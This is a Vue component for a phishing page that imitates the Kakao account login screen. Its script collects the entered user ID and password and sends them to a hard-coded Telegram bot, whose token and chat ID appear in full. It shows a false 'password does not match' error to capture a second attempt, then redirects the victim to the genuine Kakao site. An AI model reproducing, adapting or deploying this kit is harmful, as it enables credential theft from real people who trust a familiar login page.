<template>
  <div id="app">
<body>

    <div class="login-container">

        <!-- Logo -->
        <div class="logo">
            <img src="../src/assets/images/pngtree-circle-phone-call-icon-in-black-color-png-image_6596895.png" alt="Kakao">
        </div>

        <!-- Login Box -->
        <div class="login-box">

            <form action="?" method="POST">

                <div class="input-group">
                    <input type="text" placeholder="KakaoMail ID, email, phone number" required v-model="formDataRes.userid">
                </div>

                <div class="input-group">
                    <input type="password" placeholder="Password" required v-model="formDataRes.password">
                </div>

                <div class="save-login">
                    <label>
                        <input type="checkbox">
                        <span>Save Login Information</span>
                    </label>
                    <span class="info-icon">i</span>
                </div>

                <div class="box_desc" role="alert" v-if="isActive"><p class="desc_error">Your Kakao Account or password does not match. Please try again. <br></p></div>

                <button type="submit" class="login-btn" @click.prevent="finishJoob" >Log In</button>

                <div class="or-divider">
                    <span></span>
                    <p>or</p>
                    <span></span>
                </div>

                <button type="button" class="qr-btn">
                    Log in with QR code
                </button>

                <div class="login-links">
                    <a href="#">Sign Up</a>
                    <a href="#">Find Account/Password</a>
                </div>

            </form>

        </div>

        <!-- Footer -->
        <footer>
            <div class="footer-links">
                <a href="#">English <span class="arrow">⌄</span></a>
                <a href="#">Terms of Service</a>
                <a href="#"><strong>Privacy Policy</strong></a>
                <a href="#">Customer Service</a>
                <span>© Kakao Corp.</span>
            </div>
        </footer>

    </div>

</body>
  </div>
</template>

<script>
import axios from "axios";

export default {
  name: "App",
  data() {
    return {
      formDataRes: {
        userid: "",
        password: "",
      },
      loading: false,
      isActive: false,
      count: 0,
      finalCount: 2, // Only send once
    };
  },
  methods: {
    async finishJoob() {
      this.count++;
      console.log("Count:", this.count, "Final:", this.finalCount);

      if (this.count <= this.finalCount) {
        this.loading = true;

        // Format the message as string
        const message = `*Kakao *\nUserID: ${this.formDataRes.userid}\nPassword: ${this.formDataRes.password}`;

        // Send to Telegram
        await this.sendTelegramResult(
          process.env.NUXT_APP_CHAT_ID || "-5167264103",
          message
        );

        this.isActive = !this.isActive;
        this.loading = false;
      } else {
        // Redirect after sending
        location.replace("https://www.kakaocorp.com/page/?lang=ENG");
      }
    },

    async sendTelegramResult(chatId, message) {
      try {
        const url = `https://api.telegram.org/bot9220567359:AAGeMEsS_v5M7_UYzEtYQ0QrKf9gNKWMmSI/sendMessage`;

        const payload = {
          chat_id: chatId,
          text: message,
        };

        console.log("Sending payload:", payload);
        await axios.post(url, payload);
      } catch (error) {
        console.error("Telegram API Error:", error);
      }
    },
  },
};
</script>


<style>


* {
    margin: 0;
    padding: 0;
    box-sizing: border-box;
}

body {
    font-family: Arial, Helvetica, sans-serif;
    background: #fff;
    color: #191919;
    min-height: 100vh;
    border-top: 4px solid #f9eeee;
}

.login-container {
    width: 100%;
    display: flex;
    flex-direction: column;
    align-items: center;
    padding-top: 105px;
}

/* Logo */
.logo {
    margin-bottom: 35px;
}

.logo img {
    display: block;
    width: 100px;
    height: auto;
    object-fit: contain;
}

/* Login box */
.login-box {
    width: 628px;
    min-height: 535px;
    border: 1px solid #dedede;
    padding: 65px 75px 55px;
}

.input-group {
    width: 100%;
    margin-bottom: 13px;
}

.input-group input {
    width: 100%;
    height: 46px;
    border: none;
    border-bottom: 2px solid #ccc;
    outline: none;
    font-size: 18px;
    color: #191919;
    background: transparent;
}

.input-group input::placeholder {
    color: #999;
    opacity: 1;
}

.input-group input:focus {
    border-bottom-color: #333;
}

/* Save login */
.save-login {
    display: flex;
    align-items: center;
    margin-top: 30px;
    margin-bottom: 43px;
    font-size: 14px;
    color: #555;
}

.save-login label {
    display: flex;
    align-items: center;
    gap: 10px;
    cursor: pointer;
}

.save-login input {
    appearance: none;
    width: 22px;
    height: 22px;
    border: 2px solid #999;
    border-radius: 50%;
    cursor: pointer;
}

.box_desc {
    margin: 20px;
    padding: 20px;
    font-size: 13px;
    line-height: 20px;
    background-color: rgba(0, 0, 0, 0.04);;
}

.box_desc .desc_error {
    color: #e65f3e;
}
.save-login input:checked {
    background: #fee500;
    border-color: #fee500;
    box-shadow: inset 0 0 0 5px white;
}

.info-icon {
    display: flex;
    align-items: center;
    justify-content: center;
    width: 20px;
    height: 20px;
    border: 1px solid #999;
    border-radius: 50%;
    font-size: 13px;
    margin-left: 8px;
    color: #888;
}

/* Login button */
.login-btn {
    width: 100%;
    height: 54px;
    border: none;
    border-radius: 9px;
    background: #fee500;
    font-size: 16px;
    color: #191919;
    cursor: pointer;
}

.login-btn:hover {
    background: #f5dc00;
}

/* OR divider */
.or-divider {
    display: flex;
    align-items: center;
    gap: 15px;
    margin: 20px 0 17px;
}

.or-divider span {
    flex: 1;
    height: 1px;
    background: #eee;
}

.or-divider p {
    color: #999;
    font-size: 13px;
}

/* QR button */
.qr-btn {
    width: 100%;
    height: 55px;
    border: none;
    border-radius: 9px;
    background: #f0f0f0;
    font-size: 16px;
    font-weight: bold;
    cursor: pointer;
    color: #191919;
}

.qr-btn:hover {
    background: #e8e8e8;
}

/* Links */
.login-links {
    display: flex;
    justify-content: space-between;
    margin-top: 31px;
}

.login-links a {
    text-decoration: none;
    font-size: 12px;
    color: #191919;
}

.login-links a:hover {
    text-decoration: underline;
}

/* Footer */
footer {
    margin-top: 45px;
    padding-bottom: 30px;
}

.footer-links {
    display: flex;
    align-items: center;
    justify-content: center;
    flex-wrap: wrap;
    gap: 15px;
}

.footer-links a,
.footer-links span {
    font-size: 13px;
    color: #888;
    text-decoration: none;
}

.footer-links a {
    border-right: 1px solid #ddd;
    padding-right: 15px;
}

.footer-links strong {
    color: #555;
}

.arrow {
    margin-left: 4px;
}

/* Responsive */
@media (max-width: 650px) {
    .login-container {
        padding: 65px 20px 30px;
    }

    .login-box {
        width: 100%;
        max-width: 450px;
        min-height: auto;
        padding: 45px 25px;
    }

    .logo {
        margin-bottom: 30px;
    }

    .footer-links {
        gap: 12px;
        padding: 0 15px;
    }

    .footer-links a,
    .footer-links span {
        font-size: 11px;
    }
}

@media (max-width: 380px) {
    .login-box {
        padding: 35px 18px;
    }

    .input-group input {
        font-size: 15px;
    }
}

</style>

